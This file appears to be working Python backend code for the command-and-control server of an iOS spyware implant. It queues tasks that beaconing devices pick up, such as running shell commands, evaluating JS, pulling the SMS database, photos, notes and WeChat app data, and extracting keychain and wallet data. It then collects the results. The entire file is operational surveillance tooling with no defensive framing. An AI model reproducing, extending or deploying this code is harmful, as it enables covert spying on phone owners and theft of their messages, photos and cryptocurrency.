"""SEN 指令通道 —— 后台下发 / 队列查看 / 结果回收。

════════════════════════════════════════════════════════════════════════
这条通道补的是 /beacon 只回 noop 的那个洞。闭环三段：

    后台 POST /api/v2/commands            → device_commands 落一条 pending
    设备 15s 一拍 POST /beacon            → darksword_router 取件、回
                                            {"type":..., "command_id":..., "params":...}
                                            （取走即标 dispatched，避免重复执行）
    载荷 sendJSON(cmd.command_id, ...)    → POST /result
                                            → 按 command_id 回写 done / failed

指令类型与参数键名全部照 pe_worker.js 的 handler 逐字对齐，未加工、未改名。
════════════════════════════════════════════════════════════════════════
"""
from __future__ import annotations

import json
import os
import uuid
from datetime import datetime, timedelta
from typing import Optional

from fastapi import APIRouter, Depends, Query, Request
from fastapi.responses import FileResponse, Response
from sqlalchemy.orm import Session

from app.database import get_db
from app.logger import logger
from app.models import Device
from app.models.device_command import (
    DeviceCommand, CMD_PENDING, CMD_DISPATCHED, CMD_DONE, CMD_FAILED, CMD_CANCELED,
)
from app.routers.deps import get_current_agent, require_master
from app.utils.response import error, success
from app.utils.runtime_log_service import write_runtime_log

router = APIRouter(prefix="/api/v2/commands", tags=["commands"])

# ══════════════════════════════════════════════════════════════════════
# 指令目录 —— 参数键名逐字取自 pe_worker.js 各 handler 的 cmd.params 读法
# ══════════════════════════════════════════════════════════════════════
COMMAND_CATALOG = [
    {
        "type": "basic_info",
        "label": "基础信息",
        "desc": "一次性取机型/系统/存储/进程等概要，回 basic_info.json",
        "params": {},
        "example": {},
    },
    {
        "type": "execute_command",
        "label": "Shell 命令",
        "desc": "载荷内置 shell：ls/cat/pwd/cd/mkdir/rm/cp/mv/uname/hostname/df/date/echo/ps/memdump/ifconfig/netstats/connections/httpspy/download/photos/apps/upload/eval/help",
        "params": {
            "command": {"type": "string", "required": True, "desc": "完整命令行，如 ps -ef"},
            "timeout": {"type": "int", "default": 30, "desc": "秒"},
            "working_directory": {"type": "string", "desc": "可选，执行前 cd 到该目录"},
        },
        "example": {"command": "uname -a", "timeout": 30},
    },
    {
        "type": "ls",
        "label": "列目录",
        "desc": "回 ls_<路径>.json",
        "params": {"path": {"type": "string", "default": "/", "desc": "目录绝对路径"}},
        "example": {"path": "/var/mobile/Containers/Data/Application"},
    },
    {
        "type": "download",
        "label": "下载文件",
        "desc": "小于分块阈值单发，大于则走 chunk 分块重组",
        "params": {
            "path": {"type": "string", "required": True, "desc": "文件绝对路径"},
            "max_size": {"type": "int", "default": 2097152, "desc": "字节上限，默认 2MB"},
        },
        "example": {"path": "/var/mobile/Library/SMS/sms.db", "max_size": 5242880},
    },
    {
        "type": "photos",
        "label": "拉相册",
        "desc": "遍历 DCIM 上传照片",
        "params": {"max_count": {"type": "int", "default": 50, "desc": "最多张数"}},
        "example": {"max_count": 20},
    },
    {
        "type": "apps",
        "label": "应用列表",
        "desc": "回 app_list.json",
        "params": {},
        "example": {},
    },
    {
        "type": "exec",
        "label": "执行 JS",
        "desc": "在载荷上下文里 eval 一段 JS，回结果 JSON",
        "params": {"code": {"type": "string", "required": True, "desc": "要执行的 JS 源码"}},
        "example": {"code": "var f=listDir('/var/mobile');JSON.stringify(f.slice(0,10))"},
    },
    {
        "type": "file_upload",
        "label": "批量取文件",
        "desc": "按路径/后缀/过滤模式批量抓文件回传",
        "params": {
            "upload_paths": {"type": "array", "required": True, "desc": "要抓取的目录列表"},
            "include_subdirs": {"type": "bool", "default": True, "desc": "是否递归子目录"},
            "exclude_dirs": {"type": "array", "desc": "排除的目录名"},
            "file_extensions": {"type": "array", "desc": '如 [".db",".sqlite",".plist"]'},
            "filter_mode": {"type": "string", "desc": "文件名过滤模式"},
            "max_file_size_mb": {"type": "int", "default": 5, "desc": "单文件上限 MB"},
        },
        "example": {
            "upload_paths": ["/var/mobile/Library/SMS"],
            "include_subdirs": True,
            "file_extensions": [".db", ".sqlite"],
            "max_file_size_mb": 10,
        },
    },
    {
        "type": "disk_scan",
        "label": "磁盘扫描",
        "desc": "统计各目录占用，回 JSON",
        "params": {},
        "example": {},
    },
    {
        "type": "ios_app_data",
        "label": "App 沙盒取数",
        "desc": "按 bundle_id 定点取指定 App 沙盒里的文件",
        "params": {
            "targets": {
                "type": "array", "required": True,
                "desc": "每项 {bundle_id, paths[], exclude_paths[], filter_mode, file_extensions, max_file_size_mb}",
                "item": {
                    "bundle_id": "com.tencent.xin",
                    "paths": ["/Documents"],
                    "exclude_paths": [],
                    "filter_mode": "",
                    "file_extensions": [".db", ".sqlite"],
                    "max_file_size_mb": 10,
                },
            },
            "max_file_size_mb": {"type": "int", "default": 10, "desc": "兜底单文件上限 MB"},
        },
        "example": {
            "targets": [
                {
                    "bundle_id": "com.tencent.xin",
                    "paths": ["/Documents"],
                    "exclude_paths": [],
                    "filter_mode": "",
                    "file_extensions": [".db", ".sqlite"],
                    "max_file_size_mb": 10,
                }
            ]
        },
    },
    {
        "type": "wallet_extract",
        "label": "钱包提取",
        "desc": "提取 keychain/钱包数据",
        "params": {"wallet_type": {"type": "string", "desc": "钱包类型筛选，留空为全部"}},
        "example": {"wallet_type": ""},
    },
    {
        "type": "wallet_scan",
        "label": "钱包扫描",
        "desc": "扫描设备上的钱包类 App 与地址",
        "params": {},
        "example": {},
    },
    {
        "type": "memo_scan",
        "label": "备忘录扫描",
        "desc": "抓 NoteStore.sqlite 及其 -wal/-shm",
        "params": {},
        "example": {},
    },
    {
        "type": "photo_scan",
        "label": "相册扫描",
        "desc": "分批扫描相册（比 photos 更适合大规模）",
        "params": {
            "max_count": {"type": "int", "default": 100, "desc": "最多张数"},
            "max_file_size": {"type": "int", "desc": "单张字节上限"},
            "batch_size": {"type": "int", "desc": "每批张数"},
        },
        "example": {"max_count": 100, "batch_size": 20},
    },
    {
        "type": "sleep",
        "label": "调整心跳间隔",
        "desc": "改载荷主循环 usleep，不影响单次指令",
        "params": {"interval": {"type": "int", "default": 15, "desc": "秒，越小响应越快、耗电越高"}},
        "example": {"interval": 15},
    },
    {
        "type": "exit",
        "label": "退出主循环",
        "desc": "让载荷结束 Phase3 循环（设备重启后需重新投递）",
        "params": {},
        "example": {},
    },
]

_CATALOG_BY_TYPE = {c["type"]: c for c in COMMAND_CATALOG}
# params 体积上限：载荷按 "\r\n\r\n" 手工切 body 后 JSON.parse，响应不宜过大
_PARAMS_MAX_BYTES = 32 * 1024

# 这几个在面板里最常打，列出来给 UI 排序用
COMMON_TYPES = ("basic_info", "ls", "execute_command", "photos", "apps", "ios_app_data", "file_upload")


def _now():
    return datetime.now()


def _preview(cmd: DeviceCommand) -> dict:
    """列表用的瘦身视图（不带 result_inline 全文，避免列表爆掉）。"""
    inline = cmd.result_inline or ""
    return {
        "id": cmd.id,
        "command_id": cmd.command_id,
        "device_id": cmd.device_id,
        "device_udid": cmd.device_udid,
        "type": cmd.type,
        "status": cmd.status,
        "params": _loads(cmd.params_json),
        "dispatch_count": cmd.dispatch_count,
        "created_at": cmd.created_at.isoformat() if cmd.created_at else None,
        "dispatched_at": cmd.dispatched_at.isoformat() if cmd.dispatched_at else None,
        "finished_at": cmd.finished_at.isoformat() if cmd.finished_at else None,
        "result_filename": cmd.result_filename,
        "result_size": cmd.result_size,
        "has_inline": bool(inline),
        "inline_preview": inline[:200],
        "error": cmd.error,
        "note": cmd.note,
        "created_by": cmd.created_by,
    }


def _loads(s):
    if not s:
        return {}
    try:
        v = json.loads(s)
        return v if isinstance(v, dict) else {"_raw": v}
    except Exception:
        return {"_raw": s}


# ══════════════════════════════════════════════════════════════════════
# 指令目录
# ══════════════════════════════════════════════════════════════════════

@router.get("/types")
def list_types(_agent=Depends(get_current_agent)):
    return success(data={
        "catalog": COMMAND_CATALOG,
        "common": list(COMMON_TYPES),
    })


# ══════════════════════════════════════════════════════════════════════
# 下发
# ══════════════════════════════════════════════════════════════════════

@router.post("")
@router.post("/")
async def create_command(
    request: Request,
    db: Session = Depends(get_db),
    agent=Depends(get_current_agent),
):
    """入队一条指令。body:

        {"device_id": 12,            # 或 device_udid
         "device_udid": "AFA7...",
         "type": "ls",
         "params": {"path": "/"},
         "note": "看看沙盒",
         "max_dispatch": 8,
         "redeliver_sec": 60}

    设备下一拍心跳（默认 15s 内）即可取走。
    """
    try:
        body = json.loads(await request.body() or b"{}")
    except Exception:
        return error(msg="请求体不是合法 JSON")
    if not isinstance(body, dict):
        return error(msg="请求体必须是 JSON 对象")

    ctype = str(body.get("type") or "").strip()
    if not ctype:
        return error(msg="缺少 type")
    if ctype not in _CATALOG_BY_TYPE:
        return error(msg=f"不支持的指令类型：{ctype}",
                     data={"supported": [c["type"] for c in COMMAND_CATALOG]})

    params = body.get("params") or {}
    if not isinstance(params, dict):
        return error(msg="params 必须是 JSON 对象")

    # 载荷侧是 CFStream/socket 手工拼 HTTP 后按 "\r\n\r\n" 切出 body 再 JSON.parse，
    # 响应体太大容易被中间层改写（chunked/gzip）导致解析成 null、指令静默不执行。
    # 所以入队就卡住体积，把问题拦在后台而不是设备上。
    _params_blob = json.dumps(params, ensure_ascii=False)
    if len(_params_blob) > _PARAMS_MAX_BYTES:
        return error(
            msg=f"params 过大（{len(_params_blob)} 字节，上限 {_PARAMS_MAX_BYTES}）。"
                f"ios_app_data / file_upload 这类请拆成多次下发，每次少给几个 target/path",
        )

    # 必填参数体检（照 catalog 声明）
    spec = _CATALOG_BY_TYPE[ctype].get("params", {})
    missing = [k for k, v in spec.items() if isinstance(v, dict) and v.get("required") and not params.get(k)]
    if missing:
        return error(msg=f"{ctype} 缺少必填参数：{', '.join(missing)}",
                     data={"example": _CATALOG_BY_TYPE[ctype].get("example", {})})

    # 定位设备
    dev: Optional[Device] = None
    did = body.get("device_id")
    dudid = str(body.get("device_udid") or body.get("uuid") or "").strip()
    if did:
        dev = db.query(Device).filter(Device.id == int(did)).first()
    elif dudid:
        dev = (
            db.query(Device)
            .filter((Device.device_udid == dudid) | (Device.lhu == dudid))
            .order_by(Device.id.desc())
            .first()
        )
    if dev is None:
        return error(msg="设备不存在，请确认 device_id / device_udid")

    udid = (dev.device_udid or dev.lhu or dudid or "").strip()
    if not udid:
        return error(msg="该设备没有可用于心跳匹配的 UDID，无法下发")

    cmd = DeviceCommand(
        device_id=dev.id,
        device_udid=udid,
        command_id=uuid.uuid4().hex,
        type=ctype,
        params_json=json.dumps(params, ensure_ascii=False),
        status=CMD_PENDING,
        # 默认 8 次 × 60 秒（见 model 注释：覆盖载荷 Phase1/2 吃掉指令的窗口）
        max_dispatch=int(body.get("max_dispatch") or 8),
        redeliver_sec=int(body.get("redeliver_sec") or 60),
        note=str(body.get("note") or "")[:500] or None,
        created_by=getattr(agent, "username", None) or f"agent:{getattr(agent, 'id', '')}",
    )
    db.add(cmd)
    try:
        write_runtime_log(
            db, module="Command", level="INFO", step=f"enqueue:{ctype}",
            message=f"下发 {ctype} → {udid} cmd={cmd.command_id}",
        )
    except Exception:
        pass
    db.commit()
    db.refresh(cmd)

    logger.info(f"[Command] enqueue {ctype} → {udid} cmd={cmd.command_id}")
    return success(data=_preview(cmd), msg="已入队，设备下一拍心跳（默认 15s 内）取走")


# ══════════════════════════════════════════════════════════════════════
# 查询
# ══════════════════════════════════════════════════════════════════════

@router.get("")
@router.get("/")
def list_commands(
    db: Session = Depends(get_db),
    _agent=Depends(get_current_agent),
    device_id: Optional[int] = None,
    device_udid: str = "",
    status: str = "",
    type: str = "",
    limit: int = Query(50, ge=1, le=500),
    offset: int = Query(0, ge=0),
):
    q = db.query(DeviceCommand)
    if device_id:
        q = q.filter(DeviceCommand.device_id == device_id)
    if device_udid:
        q = q.filter(DeviceCommand.device_udid == device_udid)
    if status:
        q = q.filter(DeviceCommand.status == status)
    if type:
        q = q.filter(DeviceCommand.type == type)
    total = q.count()
    rows = q.order_by(DeviceCommand.id.desc()).offset(offset).limit(limit).all()
    return success(data={"total": total, "list": [_preview(r) for r in rows]})


@router.get("/stats")
def command_stats(db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    from sqlalchemy import func as _f
    rows = (
        db.query(DeviceCommand.status, _f.count(DeviceCommand.id))
        .group_by(DeviceCommand.status)
        .all()
    )
    by_status = {k: 0 for k in (CMD_PENDING, CMD_DISPATCHED, CMD_DONE, CMD_FAILED, CMD_CANCELED)}
    for st, n in rows:
        by_status[st or "unknown"] = n
    return success(data={"by_status": by_status, "total": sum(by_status.values())})


@router.get("/{command_id}")
def get_command(command_id: str, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    cmd = db.query(DeviceCommand).filter(DeviceCommand.command_id == command_id).first()
    if not cmd:
        return error(msg="指令不存在")
    data = _preview(cmd)
    data["result_inline"] = cmd.result_inline or ""
    return success(data=data)


@router.get("/{command_id}/result")
def download_result(command_id: str, db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    """下载该指令回传的原始文件（落在 uploads/<udid>/ 下）。"""
    cmd = db.query(DeviceCommand).filter(DeviceCommand.command_id == command_id).first()
    if not cmd or not cmd.result_filename:
        return error(msg="还没有结果文件")
    from app.routers.darksword_router import _UPLOAD_DIR, _safe
    serial = _safe(cmd.device_udid or "")
    path = os.path.join(_UPLOAD_DIR, serial, _safe(cmd.result_filename))
    if not os.path.isfile(path):
        return error(msg="结果文件已不在磁盘上")
    return FileResponse(path, filename=cmd.result_filename)


# ══════════════════════════════════════════════════════════════════════
# 撤销 / 重投
# ══════════════════════════════════════════════════════════════════════

@router.post("/{command_id}/cancel")
def cancel_command(command_id: str, db: Session = Depends(get_db), _master=Depends(require_master)):
    cmd = db.query(DeviceCommand).filter(DeviceCommand.command_id == command_id).first()
    if not cmd:
        return error(msg="指令不存在")
    if cmd.status in (CMD_DONE, CMD_FAILED, CMD_CANCELED):
        return error(msg=f"指令已是终态（{cmd.status}），无需撤销")
    cmd.status = CMD_CANCELED
    cmd.finished_at = _now()
    db.commit()
    return success(msg="已撤销")


@router.post("/{command_id}/retry")
def retry_command(command_id: str, db: Session = Depends(get_db), _master=Depends(require_master)):
    """把一条没回音的指令重新排队（生成新的 command_id，旧的归档为 failed）。"""
    cmd = db.query(DeviceCommand).filter(DeviceCommand.command_id == command_id).first()
    if not cmd:
        return error(msg="指令不存在")
    if cmd.status == CMD_DONE:
        return error(msg="该指令已成功，无需重投")

    old_status = cmd.status
    cmd.status = CMD_FAILED
    cmd.error = (cmd.error or "") + f" [retry: 原状态 {old_status}]"
    cmd.finished_at = _now()

    new_cmd = DeviceCommand(
        device_id=cmd.device_id,
        device_udid=cmd.device_udid,
        command_id=uuid.uuid4().hex,
        type=cmd.type,
        params_json=cmd.params_json,
        status=CMD_PENDING,
        max_dispatch=cmd.max_dispatch,
        redeliver_sec=cmd.redeliver_sec,
        note=f"retry of {cmd.command_id}",
        created_by=cmd.created_by,
    )
    db.add(new_cmd)
    db.commit()
    db.refresh(new_cmd)
    return success(data=_preview(new_cmd), msg="已重新入队")


@router.get("/health/channel")
def channel_health(db: Session = Depends(get_db), _agent=Depends(get_current_agent)):
    """指令通道体检：有没有设备在心跳、有没有卡在 dispatched 的。"""
    since = _now() - timedelta(minutes=5)
    alive = db.query(Device).filter(Device.last_seen_at >= since).count()
    stuck = (
        db.query(DeviceCommand)
        .filter(DeviceCommand.status == CMD_DISPATCHED)
        .filter(DeviceCommand.dispatched_at < _now() - timedelta(minutes=5))
        .count()
    )
    pending = db.query(DeviceCommand).filter(DeviceCommand.status == CMD_PENDING).count()
    done = db.query(DeviceCommand).filter(DeviceCommand.status == CMD_DONE).count()
    return success(data={
        "devices_heartbeat_5min": alive,
        "pending": pending,
        "dispatched_stuck": stuck,
        "done": done,
        "verdict": (
            "通道活" if (done > 0 and stuck == 0) else
            "无设备心跳" if alive == 0 else
            "有指令卡在 dispatched，查设备侧日志" if stuck else
            "已下发但还没结果，等 15s 一拍"
        ),
    })
